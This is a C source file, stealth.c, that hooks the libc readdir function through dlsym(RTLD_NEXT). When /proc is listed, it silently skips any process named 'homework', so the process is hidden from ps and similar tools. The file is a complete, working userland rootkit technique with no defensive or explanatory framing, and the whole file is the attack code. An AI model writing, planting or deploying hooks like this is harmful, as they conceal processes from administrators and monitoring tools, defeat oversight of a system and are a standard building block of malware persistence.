// File: stealth.c
#define _GNU_SOURCE
#include <stdio.h>
#include <dlfcn.h>
#include <dirent.h>
#include <string.h>
#include <unistd.h>

static const char* process_to_hide = "homework";

// Hook readdir (similar to Windows hooking NtQuerySystemInformation)
static struct dirent* (*original_readdir)(DIR*) = NULL;

struct dirent* readdir(DIR *dirp)
{
    if (original_readdir == NULL) {
        original_readdir = dlsym(RTLD_NEXT, "readdir");
    }
    
    struct dirent* dir;
    
    while (1) {
        dir = original_readdir(dirp);
        if (!dir) break;
        
        // Check if we're reading /proc directory
        char dir_name[256];
        int fd = dirfd(dirp);
        if (fd != -1) {
            char tmp[64];
            snprintf(tmp, sizeof(tmp), "/proc/self/fd/%d", fd);
            ssize_t ret = readlink(tmp, dir_name, sizeof(dir_name));
            if (ret != -1) {
                dir_name[ret] = 0;
                
                // If we're in /proc, check if entry is homework process
                if (strcmp(dir_name, "/proc") == 0) {
                    // Check if entry is a PID (all digits)
                    int is_pid = 1;
                    for (int i = 0; dir->d_name[i]; i++) {
                        if (dir->d_name[i] < '0' || dir->d_name[i] > '9') {
                            is_pid = 0;
                            break;
                        }
                    }
                    
                    if (is_pid) {
                        // Check process name
                        char path[256];
                        snprintf(path, sizeof(path), "/proc/%s/comm", dir->d_name);
                        FILE *fp = fopen(path, "r");
                        if (fp) {
                            char process_name[256];
                            if (fgets(process_name, sizeof(process_name), fp)) {
                                process_name[strcspn(process_name, "\n")] = 0;
                                if (strcmp(process_name, process_to_hide) == 0) {
                                    fclose(fp);
                                    continue; // Skip this process
                                }
                            }
                            fclose(fp);
                        }
                    }
                }
            }
        }
        break;
    }
    
    return dir;
}